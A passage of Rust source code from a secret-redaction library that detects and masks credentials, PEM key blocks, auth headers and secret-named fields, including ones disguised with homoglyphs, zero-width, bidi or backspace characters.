                    && let Some(pos) = unmatched_begins.iter().rposition(|b| b == &end_label)
                {
                    unmatched_begins.remove(pos);
                    idx = end_idx + 1;
                    continue;
                }
                let mut span_start = ls + end_m.start();
                let span_end = abs_end;
                // Walk back across immediately preceding strict PEM base64 lines.
                let mut k = idx;
                let mut seen_b64 = false;
                while k > 0 {
                    k -= 1;
                    let (pls, ple) = lines[k];
                    let prev_raw = &text[pls..ple];
                    let prev_trimmed = prev_raw.trim_matches([' ', '\t']);
                    if prev_trimmed.is_empty()
                        || PEM_HEADER_LINE_RE.is_match(prev_trimmed)
                        || is_pem_comment_line(prev_trimmed)
                    {
                        if seen_b64 {
                            span_start = pls;
                        }
                        continue;
                    }
                    let allow_short = !seen_b64 && prev_trimmed.len() >= 16;
                    if crate::private_key_block::is_strict_pem_base64_line(prev_raw, allow_short) {
                        seen_b64 = true;
                        span_start = pls;
                        continue;
                    }
                    break;
                }
                spans.push((span_start, span_end));
                idx = end_idx + 1;
                continue;
            }
        }
        idx += 1;
    }
    spans
}

fn mask_standalone_pem_ends(text: &str) -> String {
    let mut spans = collect_standalone_pem_end_spans(text);
    if spans.is_empty() {
        return text.to_owned();
    }
    spans.sort_unstable();
    replace_sorted_spans(text, spans, MASK)
}

#[inline]
fn is_generic_kv_name_key(key: &str) -> bool {
    let folded = strip_obfuscation_and_fold_view(key);
    let trimmed = folded.as_str().trim();
    matches!(
        trimmed.to_ascii_lowercase().as_str(),
        "k" | "key" | "name" | "field"
    )
}

#[inline]
fn is_generic_kv_value_key(key: &str) -> bool {
    let folded = strip_obfuscation_and_fold_view(key);
    let trimmed = folded.as_str().trim();
    matches!(trimmed.to_ascii_lowercase().as_str(), "v" | "val" | "value")
}

fn is_sensitive_kv_held_key(
    held_key: &str,
    context: &RedactionContext,
    operators: Operators,
) -> bool {
    let trimmed = held_key.trim();
    if trimmed.is_empty() || should_skip_secret_field_key(trimmed) {
        return false;
    }
    if operators == Operators::Keep && crate::secret_corpus::is_excluded_judge_name(trimmed) {
        return false;
    }
    if is_sensitive_field_name_ctx(trimmed, context) {
        return true;
    }
    let stripped = strip_obfuscation_and_fold_view(trimmed);
    if stripped.is_modified() {
        let s = stripped.as_str().trim();
        if !s.is_empty()
            && !should_skip_secret_field_key(s)
            && (operators == Operators::Mask || !crate::secret_corpus::is_excluded_judge_name(s))
            && is_sensitive_field_name_ctx(s, context)
        {
            return true;
        }
    }
    false
}

/// Parse a raw or JSON-escaped quoted string starting at `pos` in `text`.
/// Returns `(inner_start, inner_end, after_close, unescaped_preview)`.
fn parse_kv_quoted_string(text: &str, pos: usize) -> Option<(usize, usize, usize, String)> {
    let bytes = text.as_bytes();
    let mut bs = 0usize;
    while pos + bs < bytes.len() && bytes[pos + bs] == b'\\' {
        bs += 1;
    }
    let q_pos = pos + bs;
    let &quote = bytes.get(q_pos)?;
    if !matches!(quote, b'"' | b'\'') {
        return None;
    }
    if quote == b'\'' && bs > 0 {
        return None;
    }
    let inner_start = q_pos + 1;
    let mut i = inner_start;
    let mut run_bs = 0usize;
    while i < bytes.len() {
        let b = bytes[i];
        if b == b'\\' {
            run_bs += 1;
            i += 1;
            continue;
        }
        if b == quote {
            let is_close = if bs == 0 {
                run_bs.is_multiple_of(2)
            } else {
                run_bs == bs
            };
            if is_close {
                let inner_end = i - bs;
                let raw_inner = &text[inner_start..inner_end];
                let unescaped = if raw_inner.contains('\\') {
                    raw_inner.replace("\\\"", "\"").replace("\\\\", "\\")
                } else {
                    raw_inner.to_owned()
                };
                return Some((inner_start, inner_end, i + 1, unescaped));
            }
        }
        run_bs = 0;
        i += 1;
    }
    None
}

/// Collect byte spans of sibling `"v"` / `"val"` / `"value"` fields inside
/// `{...}` objects where a generic `"k"` / `"key"` / `"name"` / `"field"`
/// sibling holds a sensitive key name (X15). Supports arbitrary key order,
/// intervening sibling fields, nested objects/arrays, and raw or JSON-escaped
/// quotes in linear time.
fn collect_kv_pair_value_spans(
    text: &str,
    context: &RedactionContext,
    operators: Operators,
) -> Vec<(usize, usize)> {
    if !text.contains('{') || !text.contains(':') {
        return Vec::new();
    }
    enum KvFrame {
        Array {
            parent_val_start: Option<usize>,
        },
        Object {
            parent_val_start: Option<usize>,
            expect_key: bool,
            pending_key: Option<String>,
            after_colon: bool,
            sensitive_key: bool,
            /// `(mask_start, mask_end, quoted)`
            value_targets: Vec<(usize, usize, bool)>,
        },
    }

    let bytes = text.as_bytes();
    let mut stack: Vec<KvFrame> = Vec::new();
    let mut spans: Vec<(usize, usize)> = Vec::new();
    let mut i = 0usize;

    let skip_ws = |mut idx: usize| -> usize {
        while idx < bytes.len() {
            if matches!(bytes[idx], b' ' | b'\t' | b'\r' | b'\n') {
                idx += 1;
                continue;
            }
            if bytes[idx] == b'\\'
                && matches!(bytes.get(idx + 1), Some(b'n' | b'r' | b't'))
                && idx + 2 <= bytes.len()
            {
                idx += 2;
                continue;
            }
            break;
        }
        idx
    };

    while i < bytes.len() {
        let b = bytes[i];
        if stack.is_empty() {
            if b == b'{' {
                stack.push(KvFrame::Object {
                    parent_val_start: None,
                    expect_key: true,
                    pending_key: None,
                    after_colon: false,
                    sensitive_key: false,
                    value_targets: Vec::new(),
                });
            }
            i += 1;
            continue;
        }

        if let Some(KvFrame::Object {
            expect_key,
            pending_key,
            after_colon,
            sensitive_key,
            value_targets,
            ..
        }) = stack.last_mut()
        {
            if *expect_key {
                let ws_end = skip_ws(i);
                if ws_end != i {
                    i = ws_end;
                    continue;
                }
                if i < bytes.len() && bytes[i] == b'}' {
                    // Empty object or trailing comma before `}`; handled below.
                    *expect_key = false;
                } else if let Some((_, _, after_q, key_text)) = parse_kv_quoted_string(text, i) {
                    let colon_at = skip_ws(after_q);
                    if bytes.get(colon_at) == Some(&b':') {
                        *pending_key = Some(key_text);
                        *expect_key = false;
                        *after_colon = true;
                        i = colon_at + 1;
                        continue;
                    }
                    *expect_key = false;
                    i = after_q;
                    continue;
                } else {
                    *expect_key = false;
                }
            } else if *after_colon {
                let ws_end = skip_ws(i);
                if ws_end != i {
                    i = ws_end;
                    continue;
                }
                if i >= bytes.len() {
                    break;
                }
                let cur_b = bytes[i];
                if cur_b == b'{' || cur_b == b'[' {
                    let key_is_val = pending_key.as_deref().is_some_and(is_generic_kv_value_key);
                    *pending_key = None;
                    *after_colon = false;
                    if stack.len() < crate::scan_view::MAX_JSON_SCAN_DEPTH {
                        if cur_b == b'{' {
                            stack.push(KvFrame::Object {
                                parent_val_start: key_is_val.then_some(i),
                                expect_key: true,
                                pending_key: None,
                                after_colon: false,
                                sensitive_key: false,
                                value_targets: Vec::new(),
                            });
                        } else {
                            stack.push(KvFrame::Array {
                                parent_val_start: key_is_val.then_some(i),
                            });
                        }
                    }
                    i += 1;
                    continue;
                }
                if let Some((inner_s, inner_e, after_q, val_text)) = parse_kv_quoted_string(text, i)
                {
                    if let Some(k) = pending_key.take() {
                        if is_generic_kv_name_key(&k)
                            && is_sensitive_kv_held_key(&val_text, context, operators)
                        {
                            *sensitive_key = true;
                        } else if is_generic_kv_value_key(&k) && inner_s < inner_e {
                            value_targets.push((inner_s, inner_e, true));
                        }
                    }
                    *after_colon = false;
                    i = after_q;
                    continue;
                }
                // Bare scalar (`12345`, `true`, `false`, `null`, etc.).
                let val_start = i;
                while i < bytes.len()
                    && !matches!(bytes[i], b',' | b'}' | b']' | b' ' | b'\t' | b'\r' | b'\n')
                {
                    i += 1;
                }
                if let Some(k) = pending_key.take()
                    && is_generic_kv_value_key(&k)
                    && val_start < i
                {
                    let scalar = &text[val_start..i];
                    if !matches!(scalar, "true" | "false" | "null") {
                        value_targets.push((val_start, i, false));
                    }
                }
                *after_colon = false;
                continue;
            }
        }

        // General structural navigation inside active object/array frames.
        if (matches!(b, b'"' | b'\'') || (b == b'\\' && bytes.get(i + 1) == Some(&b'"')))
            && let Some((_, _, after_q, _)) = parse_kv_quoted_string(text, i)
        {
            i = after_q;
            continue;
        }
        match b {
            b'{' if stack.len() < crate::scan_view::MAX_JSON_SCAN_DEPTH => {
                stack.push(KvFrame::Object {
                    parent_val_start: None,
                    expect_key: true,
                    pending_key: None,
                    after_colon: false,
                    sensitive_key: false,
                    value_targets: Vec::new(),
                });
            }
            b'[' if stack.len() < crate::scan_view::MAX_JSON_SCAN_DEPTH => {
                stack.push(KvFrame::Array {
                    parent_val_start: None,
                });
            }
            b',' => {
                if let Some(KvFrame::Object {
                    expect_key,
                    pending_key,
                    after_colon,
                    ..
                }) = stack.last_mut()
                {
                    *expect_key = true;
                    *pending_key = None;
                    *after_colon = false;
                }
            }
            b'}' => {
                if let Some(KvFrame::Object {
                    parent_val_start,
                    sensitive_key,
                    value_targets,
                    ..
                }) = stack.pop()
                {
                    if sensitive_key {
                        for (ms, me, quoted) in value_targets {
                            let inner = &text[ms..me];
                            if inner.is_empty() || crate::secret_corpus::is_redaction_marker(inner)
                            {
                                continue;
                            }
                            if operators == Operators::Keep
                                && (crate::secret_corpus::looks_like_path_or_url(inner)
                                    || crate::judge_mask::contains_shell_expression(inner, false)
                                    || (!quoted && holds_operator(inner)))
                            {
                                continue;
                            }
                            spans.push((ms, me));
                        }
                    }
                    if let Some(vs) = parent_val_start
                        && let Some(KvFrame::Object { value_targets, .. }) = stack.last_mut()
                    {
                        value_targets.push((vs, i + 1, false));
                    }
                }
            }
            b']' => {
                if let Some(KvFrame::Array { parent_val_start }) = stack.pop()
                    && let Some(vs) = parent_val_start
                    && let Some(KvFrame::Object { value_targets, .. }) = stack.last_mut()
                {
                    value_targets.push((vs, i + 1, false));
                }
            }
            _ => {}
        }
        i += 1;
    }
    spans
}

fn mask_kv_pair_objects(text: &str, context: &RedactionContext, operators: Operators) -> String {
    let mut spans = collect_kv_pair_value_spans(text, context, operators);
    if spans.is_empty() {
        return text.to_owned();
    }
    spans.sort_unstable();
    replace_sorted_spans(text, spans, MASK)
}

static OBFUSCATED_QUOTED_FIELD_RULE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(
        r#"(?i)(?:\\?["'])([a-z0-9_.-]+)(?:\\?["'])((?:\s|\\+[tnr])*:(?:\s|\\+[tnr])*)(\\"[^"\r\n]*?\\"|"[^"\r\n]*"|'[^'\r\n]*'|[^\s;&|<>"',}\]]+)"#,
    )
    .expect("static obfuscated quoted field rule")
});

/// Detect credentials/headers/fields/PEM blocks after stripping ANSI CSI/OSC,
/// `\x08` backspace (both drop and overwrite models), `\0`, zero-width,
/// combining marks, variation selectors, bidi controls (including RLO reversal),
/// and fullwidth ASCII, then mask the exact original byte spans.
fn collect_obfuscated_spans(
    text: &str,
    context: &RedactionContext,
    operators: Operators,
    clean: &str,
    map_span: &dyn Fn(usize, usize) -> (usize, usize),
    require_modified_span: bool,
    spans: &mut Vec<(usize, usize)>,
) {
    // On Judge surfaces (`Operators::Keep`) or confusable-folded scans, skip
    // matches whose original slice holds no obfuscation characters so benign
    // combining marks/Cyrillic text elsewhere cannot alter unrelated raw rules.
    let skip_unobfuscated_keep = |s: usize, e: usize| -> bool {
        if operators != Operators::Keep && !require_modified_span {
            return false;
        }
        let (os, oe) = map_span(s, e);
        text.get(os..oe) == Some(&clean[s..e])
    };
    for (s, e) in crate::private_key_block::find_pem_spans(clean)
        .into_iter()
        .chain(collect_pem_comment_block_spans(clean, operators))
        .chain(collect_standalone_pem_end_spans(clean))
    {
        if skip_unobfuscated_keep(s, e) {
            continue;
        }
        let (os, oe) = map_span(s, e);
        if os < oe {
            spans.push((os, oe));
        }
    }
    {
        let mut pos = 0usize;
        while pos < clean.len()
            && let Some(caps) = AUTH_HEADER_RULE.captures_at(clean, pos)
        {
            let (Some(whole), Some(prefix_m), Some(val_m)) =
                (caps.get(0), caps.get(1), caps.get(2))
            else {
                break;
            };
            if crate::scan_view::is_comparison_assignment(prefix_m.as_str(), val_m.as_str()) {
                let (after_eq, secret_rep) = comparison_secret_replacement(
                    clean,
                    val_m.start(),
                    val_m.as_str(),
                    operators,
                    true,
                );
                if let Some((rs, re, _)) = secret_rep {
                    if !skip_unobfuscated_keep(whole.start(), re) {
                        let (os, oe) = map_span(rs, re);
                        if os < oe {
                            spans.push((os, oe));
                        }
                    }
                    pos = advance_pos_boundary(clean, pos, re);
                } else {
                    pos = advance_pos_boundary(clean, pos, after_eq);
                }
                continue;
            }
            if !skip_unobfuscated_keep(whole.start(), whole.end()) {
                let eff_val_end =
                    trim_invalid_auth_obs_fold(clean, whole.start(), val_m.start(), val_m.end());
                if eff_val_end > val_m.start() {
                    let (_, core_val) = strip_leading_auth_ws(&clean[val_m.start()..eff_val_end]);
                    let (_, inner, _, _) = split_value_quotes(core_val);
                    if !inner.trim().is_empty()
                        && !crate::secret_corpus::is_redaction_marker(inner.trim())
                    {
                        let (os, oe) = map_span(val_m.start(), eff_val_end);
                        if os < oe {
                            spans.push((os, oe));
                        }
                    }
                }
            }
            pos = advance_pos_boundary(clean, pos, whole.end());
        }
    }
    for caps in SCHEME_RULE.captures_iter(clean) {
        let (Some(whole), Some(prefix_m), Some(scheme_m), Some(val_m)) = (
            caps.get(0),
            caps.get(1),
            caps.get(2).or_else(|| caps.get(3)),
            caps.get(4),
        ) else {
            continue;
        };
        if !is_valid_scheme_obs_fold(
            clean,
            scheme_m.start(),
            scheme_m.end(),
            prefix_m.end(),
            val_m.end(),
        ) {
            continue;
        }
        if skip_unobfuscated_keep(whole.start(), whole.end()) {
            continue;
        }
        if !crate::secret_corpus::is_credential_like_scheme_value_for(
            scheme_m.as_str(),
            val_m.as_str(),
        ) || crate::secret_corpus::is_redaction_marker(val_m.as_str())
        {
            continue;
        }
        let (os, oe) = map_span(val_m.start(), val_m.end());
        if os < oe {
            spans.push((os, oe));
        }
    }
    let secret_rule = match operators {
        Operators::Mask => &*SECRET_FIELD_RULE,
        Operators::Keep => &*SECRET_FIELD_RULE_KEEP,
    };
    {
        let mut pos = 0usize;
        while pos < clean.len()
            && let Some(caps) = secret_rule.captures_at(clean, pos)
        {
            let (Some(whole), Some(prefix_m), Some(key_m), Some(val_m)) =
                (caps.get(0), caps.get(1), caps.get(2), caps.get(3))
            else {
                break;
            };
            if crate::scan_view::is_comparison_assignment(prefix_m.as_str(), val_m.as_str()) {
                let (after_eq, secret_rep) = if should_skip_secret_field_key(key_m.as_str()) {
                    let eq_len = val_m
                        .as_str()
                        .bytes()
                        .take_while(|&b| b == b'=')
                        .count()
                        .max(1);
                    (val_m.start() + eq_len, None)
                } else {
                    comparison_secret_replacement(
                        clean,
                        val_m.start(),
                        val_m.as_str(),
                        operators,
                        false,
                    )
                };
                if let Some((rs, re, _)) = secret_rep {
                    if !skip_unobfuscated_keep(whole.start(), re) {
                        let (os, oe) = map_span(rs, re);
                        if os < oe {
                            spans.push((os, oe));
                        }
                    }
                    pos = advance_pos_boundary(clean, pos, re);
                } else {
                    pos = advance_pos_boundary(clean, pos, after_eq);
                }
                continue;
            }
            if clean[key_m.end()..val_m.start()].contains(['\n', '\r'])
                || skip_unobfuscated_keep(whole.start(), whole.end())
                || should_skip_secret_field_key(key_m.as_str())
            {
                pos = advance_pos_boundary(clean, pos, val_m.start());
                continue;
            }
            let core_val = strip_leading_bs_continuations(val_m.as_str());
            let (_, inner, _, single_quoted) = split_value_quotes(core_val);
            if inner.is_empty() || crate::secret_corpus::is_redaction_marker(inner) {
                pos = advance_pos_boundary(clean, pos, whole.end());
                continue;
            }
            if operators == Operators::Keep
                && (blank_quoted(core_val)
                    || crate::secret_corpus::is_excluded_judge_name(key_m.as_str())
                    || crate::secret_corpus::looks_like_path_or_url(inner)
                    || crate::judge_mask::contains_shell_expression(inner, single_quoted))
            {
                pos = advance_pos_boundary(clean, pos, val_m.start());
                continue;
            }
            let (os, oe) = map_span(val_m.start(), val_m.end());
            if os < oe {
                spans.push((os, oe));
            }
            pos = advance_pos_boundary(clean, pos, whole.end());
        }
    }
    for (s, e) in collect_kv_pair_value_spans(clean, context, operators) {
        if skip_unobfuscated_keep(s, e) {
            continue;
        }
        let (os, oe) = map_span(s, e);
        if os < oe {
            spans.push((os, oe));
        }
    }
    for caps in SECRET_FLAG_RULE.captures_iter(clean) {
        let (Some(whole), Some(val_m)) = (caps.get(0), caps.get(2)) else {
            continue;
        };
        if skip_unobfuscated_keep(whole.start(), whole.end()) {
            continue;
        }
        let (_, inner, _, _) = split_value_quotes(strip_leading_bs_continuations(val_m.as_str()));
        if inner.is_empty() || crate::secret_corpus::is_redaction_marker(inner) {
            continue;
        }
        let (os, oe) = map_span(val_m.start(), val_m.end());
        if os < oe {
            spans.push((os, oe));
        }
    }
    for caps in URL_CREDENTIALS_RULE.captures_iter(clean) {
        let (Some(whole), Some(val_m)) = (caps.get(0), caps.get(3)) else {
            continue;
        };
        if skip_unobfuscated_keep(whole.start(), whole.end()) {
            continue;
        }
        if crate::secret_corpus::is_redaction_marker(val_m.as_str()) {
            continue;
        }
        let (os, oe) = map_span(val_m.start(), val_m.end());
        if os < oe {
            spans.push((os, oe));
        }
    }
    for caps in BACKSLASH_URL_CREDENTIALS_RULE.captures_iter(clean) {
        let (Some(whole), Some(val_m)) = (caps.get(0), caps.get(2)) else {
            continue;
        };
        if skip_unobfuscated_keep(whole.start(), whole.end()) {
            continue;
        }
        if crate::secret_corpus::is_redaction_marker(val_m.as_str()) {
            continue;
        }
        let (os, oe) = map_span(val_m.start(), val_m.end());
        if os < oe {
            spans.push((os, oe));
        }
    }
    for caps in PROTOCOL_RELATIVE_URL_CREDENTIALS_RULE.captures_iter(clean) {
        let (Some(whole), Some(val_m)) = (caps.get(0), caps.get(3)) else {
            continue;
        };
        if skip_unobfuscated_keep(whole.start(), whole.end()) {
            continue;
        }
        if crate::secret_corpus::is_redaction_marker(val_m.as_str()) {
            continue;
        }
        let (os, oe) = map_span(val_m.start(), val_m.end());
        if os < oe {
            spans.push((os, oe));
        }
    }
    for caps in QUERY_SECRET_RULE.captures_iter(clean) {
        let (Some(whole), Some(name_m), Some(val_m)) = (caps.get(0), caps.get(2), caps.get(3))
        else {
            continue;
        };
        if skip_unobfuscated_keep(whole.start(), whole.end()) {
            continue;
        }
        if crate::secret_corpus::is_redaction_marker(val_m.as_str()) {
            continue;
        }
        if name_m.as_str().eq_ignore_ascii_case("code")
            && (val_m.as_str().len() < 4
                || (val_m.as_str().len() <= 5
                    && val_m.as_str().bytes().all(|b| b.is_ascii_digit())))
        {
            continue;
        }
        let (os, oe) = map_span(val_m.start(), val_m.end());
        if os < oe {
            spans.push((os, oe));
        }
    }
    if operators == Operators::Mask {
        for caps in COOKIE_LINE_RULE.captures_iter(clean) {
            let (Some(whole), Some(prefix)) = (caps.get(0), caps.get(1)) else {
                continue;
            };
            if prefix.end() < whole.end() {
                let (os, oe) = map_span(prefix.end(), whole.end());
                if os < oe {
                    spans.push((os, oe));
                }
            }
        }
    }
    for caps in OBFUSCATED_QUOTED_FIELD_RULE.captures_iter(clean) {
        let (Some(whole), Some(key_m), Some(val_m)) = (caps.get(0), caps.get(1), caps.get(3))
        else {
            continue;
        };
        if skip_unobfuscated_keep(whole.start(), whole.end()) {
            continue;
        }
        let raw_val = val_m.as_str();
        let (_, inner, _, _) = split_value_quotes(raw_val);
        if inner.is_empty() || crate::secret_corpus::is_redaction_marker(inner) {
            continue;
        }
        let kind = if raw_val.starts_with(['"', '\'', '\\']) {
            quoted_fields::ValueKind::Text
        } else if matches!(raw_val, "true" | "false" | "null")
            || raw_val
                .bytes()
                .all(|b| b.is_ascii_digit() || b == b'.' || b == b'-')
        {
            quoted_fields::ValueKind::Literal
        } else {
            quoted_fields::ValueKind::Text
        };
        if quoted_fields::masks_field(key_m.as_str(), kind, context) {
            let (os, oe) = map_span(val_m.start(), val_m.end());
            if os < oe {
                spans.push((os, oe));
            }
        }
    }
    if context.configured_keys_active {
        let field_patterns = match operators {
            Operators::Mask => FIELDS.iter(),
            Operators::Keep => FIELDS_KEEP.iter(),
        };
        for pattern in field_patterns {
            let mut pos = 0usize;
            while pos < clean.len()
                && let Some(caps) = pattern.captures_at(clean, pos)
            {
                let (Some(whole), Some(key_m), Some(sep_m)) =
                    (caps.get(0), caps.get(1), caps.get(2))
                else {
                    break;
                };
                let key = key_m.as_str().trim_start_matches('-');
                let val_start = sep_m.end();
                let val_end = whole.end();
                let raw_val = &clean[val_start..val_end];
                if crate::scan_view::is_comparison_assignment(sep_m.as_str(), raw_val) {
                    let (after_eq, secret_rep) = if !is_sensitive_key(key, context) {
                        let eq_len = raw_val.bytes().take_while(|&b| b == b'=').count().max(1);
                        (val_start + eq_len, None)
                    } else {
                        comparison_secret_replacement(clean, val_start, raw_val, operators, false)
                    };
                    if let Some((rs, re, _)) = secret_rep {
                        if !skip_unobfuscated_keep(whole.start(), re) {
                            let (os, oe) = map_span(rs, re);
                            if os < oe {
                                spans.push((os, oe));
                            }
                        }
                        pos = advance_pos_boundary(clean, pos, re);
                    } else {
                        pos = advance_pos_boundary(clean, pos, after_eq);
                    }
                    continue;
                }
                if skip_unobfuscated_keep(whole.start(), whole.end())
                    || !is_sensitive_key(key, context)
                {
                    pos = advance_pos_boundary(clean, pos, whole.end());
                    continue;
                }
                let core_val = strip_leading_bs_continuations(raw_val);
                let (_, inner, _, single_quoted) = split_value_quotes(core_val);
                let effective_inner =
                    if operators == Operators::Keep && core_val.starts_with(['"', '\'']) {
                        inner
                    } else {
                        crate::judge_mask::trim_unbalanced_trailing_parens(inner).0
                    };
                if effective_inner.is_empty()
                    || crate::secret_corpus::is_redaction_marker(effective_inner)
                {
                    pos = advance_pos_boundary(clean, pos, whole.end());
                    continue;
                }
                if operators == Operators::Keep
                    && (blank_quoted(core_val)
                        || crate::secret_corpus::is_excluded_judge_name(key)
                        || crate::secret_corpus::looks_like_path_or_url(effective_inner)
                        || crate::judge_mask::contains_shell_expression(
                            effective_inner,
                            single_quoted,
                        ))
                {
                    pos = advance_pos_boundary(clean, pos, val_start);
                    continue;
                }
                let (os, oe) = map_span(val_start, val_end);
                if os < oe {
                    spans.push((os, oe));
                }
                pos = advance_pos_boundary(clean, pos, whole.end());
            }
        }
    }
}

fn mask_obfuscated_spans(text: &str, context: &RedactionContext, operators: Operators) -> String {
    let rlo_views = build_reversed_rlo_views(text);
    if rlo_views.bounds_exceeded {
        return MASK.to_owned();
    }
    let mut spans: Vec<(usize, usize)> = Vec::new();
    let strip_view = strip_obfuscation_view(text);
    if strip_view.is_modified() {
        collect_obfuscated_spans(
            text,
            context,
            operators,
            strip_view.as_str(),
            &|s, e| strip_view.orig_span(s, e),
            false,
            &mut spans,
        );
    }
    if has_confusable_chars(text) {
        let fold_view = strip_obfuscation_and_fold_view(text);
        if fold_view.is_modified() {
            collect_obfuscated_spans(
                text,
                context,
                operators,
                fold_view.as_str(),
                &|s, e| fold_view.orig_span(s, e),
                true,
                &mut spans,
            );
        }
    }
    if text.contains('\x08') {
        let bs_view = backspace_resolved_view(text);
        if bs_view.is_modified() {
            collect_obfuscated_spans(
                text,
                context,
                operators,
                bs_view.as_str(),
                &|s, e| bs_view.orig_span(s, e),
                false,
                &mut spans,
            );
        }
    }
    if has_bare_cr(text) {
        let cr_view = bare_cr_stripped_view(text);
        if cr_view.is_modified() {
            collect_obfuscated_spans(
                text,
                context,
                operators,
                cr_view.as_str(),
                &|s, e| cr_view.orig_span(s, e),
                false,
                &mut spans,
            );
        }
    }
    for rlo in &rlo_views.views {
        collect_obfuscated_spans(
            text,
            context,
            operators,
            &rlo.text,
            &|s, e| rlo.orig_span(s, e),
            false,
            &mut spans,
        );
    }
    if spans.is_empty() {
        text.to_owned()
    } else {
        spans.sort_unstable();
        replace_sorted_spans(text, spans, MASK)
    }
}

/// Mask secret-named fields whose names contain Cyrillic/Greek homoglyphs
/// (`pаssword=secret`, `tоken: secret`, `pаss\u{200b}word=secret`, R2-2, H12-10).
fn mask_homoglyph_secret_fields(
    text: &str,
    context: &RedactionContext,
    operators: Operators,
) -> String {
    let view = strip_obfuscation_and_fold_view(text);
    if !view.is_modified() {
        return text.to_owned();
    }
    let folded = view.as_str();
    let rule = match operators {
        Operators::Mask => &*SECRET_FIELD_RULE,
        Operators::Keep => &*SECRET_FIELD_RULE_KEEP,
    };
    let mut spans = Vec::new();
    let mut pos = 0usize;
    while pos < folded.len()
        && let Some(caps) = rule.captures_at(folded, pos)
    {
        let (Some(whole), Some(prefix_m), Some(key_m), Some(val_m)) =
            (caps.get(0), caps.get(1), caps.get(2), caps.get(3))
        else {
            break;
        };
        let key = key_m.as_str();
        if crate::scan_view::is_comparison_assignment(prefix_m.as_str(), val_m.as_str()) {
            let (orig_k_start, orig_k_end) = view.orig_span(key_m.start(), key_m.end());
            let (after_eq, secret_rep) =
                if &text[orig_k_start..orig_k_end] == key || should_skip_secret_field_key(key) {
                    let eq_len = val_m
                        .as_str()
                        .bytes()
                        .take_while(|&b| b == b'=')
                        .count()
                        .max(1);
                    (val_m.start() + eq_len, None)
                } else {
                    comparison_secret_replacement(
                        folded,
                        val_m.start(),
                        val_m.as_str(),
                        operators,
                        false,
                    )
                };
            if let Some((rs, re, _)) = secret_rep {
                let (orig_v_start, orig_v_end) = view.orig_span(rs, re);
                if orig_v_start < orig_v_end {
                    spans.push((orig_v_start, orig_v_end));
                }
                pos = advance_pos_boundary(folded, pos, re);
            } else {
                pos = advance_pos_boundary(folded, pos, after_eq);
            }
            continue;
        }
        if folded[key_m.end()..val_m.start()].contains(['\n', '\r'])
            || should_skip_secret_field_key(key)
        {
            pos = advance_pos_boundary(folded, pos, val_m.start());
            continue;
        }
        let (orig_k_start, orig_k_end) = view.orig_span(key_m.start(), key_m.end());
        if &text[orig_k_start..orig_k_end] == key {
            pos = advance_pos_boundary(folded, pos, val_m.start());
            continue;
        }
        let (orig_v_start, orig_v_end) = view.orig_span(val_m.start(), val_m.end());
        let raw_val = &text[orig_v_start..orig_v_end];
        let core_val = strip_leading_bs_continuations(raw_val);
        let (open, inner, _, single_quoted) = split_value_quotes(core_val);
        let effective_inner = if open.is_empty() {
            crate::judge_mask::trim_unbalanced_trailing_parens(inner).0
        } else {
            inner
        };
        if effective_inner.is_empty() || crate::secret_corpus::is_redaction_marker(effective_inner)
        {
            pos = advance_pos_boundary(folded, pos, whole.end());
            continue;
        }
        if operators == Operators::Keep
            && (blank_quoted(core_val)
                || crate::secret_corpus::is_excluded_judge_name(key)
                || crate::secret_corpus::looks_like_path_or_url(effective_inner)
                || crate::judge_mask::contains_shell_expression(effective_inner, single_quoted))
        {
            pos = advance_pos_boundary(folded, pos, val_m.start());
            continue;
        }
        spans.push((orig_v_start, orig_v_end));
        pos = advance_pos_boundary(folded, pos, whole.end());
    }
    // Also catch Cyrillic/Greek homoglyph JSON quoted field names in raw text
    // (`"p\u{0430}ssword": "secret"`, `\"t\u{043e}ken\": \"secret\"`).
    static HOMOGLYPH_QUOTED_FIELD_RULE: LazyLock<Regex> = LazyLock::new(|| {
        Regex::new(
            r#"(?i)(?:\\?["'])([a-z0-9_.-]+)(?:\\?["'])((?:\s|\\+[tnr])*:(?:\s|\\+[tnr])*)(\\"[^"\r\n]*?\\"|"[^"\r\n]*"|'[^'\r\n]*'|[^\s;&|<>"',}\]]+)"#,
        )
        .expect("static homoglyph quoted field rule")
    });
    for caps in HOMOGLYPH_QUOTED_FIELD_RULE.captures_iter(folded) {
        let (Some(key_m), Some(val_m)) = (caps.get(1), caps.get(3)) else {
            continue;
        };
        let key = key_m.as_str();
        let (orig_k_start, orig_k_end) = view.orig_span(key_m.start(), key_m.end());
        if &text[orig_k_start..orig_k_end] == key {
            continue;
        }
        let (orig_v_start, orig_v_end) = view.orig_span(val_m.start(), val_m.end());
        let raw_val = &text[orig_v_start..orig_v_end];
        let (_, inner, _, single_quoted) = split_value_quotes(raw_val);
        if inner.is_empty() || crate::secret_corpus::is_redaction_marker(inner) {
            continue;
        }
        let kind = if raw_val.starts_with(['"', '\'', '\\']) {
            quoted_fields::ValueKind::Text
        } else if matches!(raw_val, "true" | "false" | "null")
            || raw_val
                .bytes()
                .all(|b| b.is_ascii_digit() || b == b'.' || b == b'-')
        {
            quoted_fields::ValueKind::Literal
        } else {
            quoted_fields::ValueKind::Text
        };
        if !quoted_fields::masks_field(key, kind, context) {
            continue;
        }
        if operators == Operators::Keep
            && (blank_quoted(raw_val)
                || crate::secret_corpus::is_excluded_judge_name(key)
                || crate::secret_corpus::looks_like_path_or_url(inner)
                || crate::judge_mask::contains_shell_expression(inner, single_quoted))
        {
            continue;
        }
        spans.push((orig_v_start, orig_v_end));
    }
    if spans.is_empty() {
        text.to_owned()
    } else {
        spans.sort_unstable();
        replace_sorted_spans(text, spans, MASK)
    }
}

/// Bracket-indexed secret assignments (`auth[token]=VAL`, `env['SECRET_KEY']=VAL`,
/// `user[credentials][secret]=VAL`, NEW-H39-01).
static BRACKETED_SECRET_RULE: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        r"(?i)(",
        credential_start!(),
        r#"([a-z0-9_.-]+)((?:\[(?:\\*["'][^"'\r\n\[\]]+\\*["']|[^\]\r\n\[\]=]+)\])+)[ \t]*((?::=|=>|\+=|\|\|=|\?\?=|=|:))[ \t]*)((?:"#,
        bs_line_cont!(),
        r#"+)?(?:"#,
        quoted_concat_value_alt!(),
        r#"|\\"[^"\r\n]*?\\"|(?:[rR][bBfF]|[bBfF][rR]|[rRbBuUfF])?(?:"(?:[^"\\\r\n]|\\(?:\r?\n|.))*"|'(?:[^'\\\r\n]|\\\r?\n|\\)*')|"#,
        bare_val_mask!(),
        r"))",
    ))
    .expect("static bracketed secret rule")
});

/// Judge-surface (`Operators::Keep`) variant of [`BRACKETED_SECRET_RULE`].
static BRACKETED_SECRET_RULE_KEEP: LazyLock<Regex> = LazyLock::new(|| {
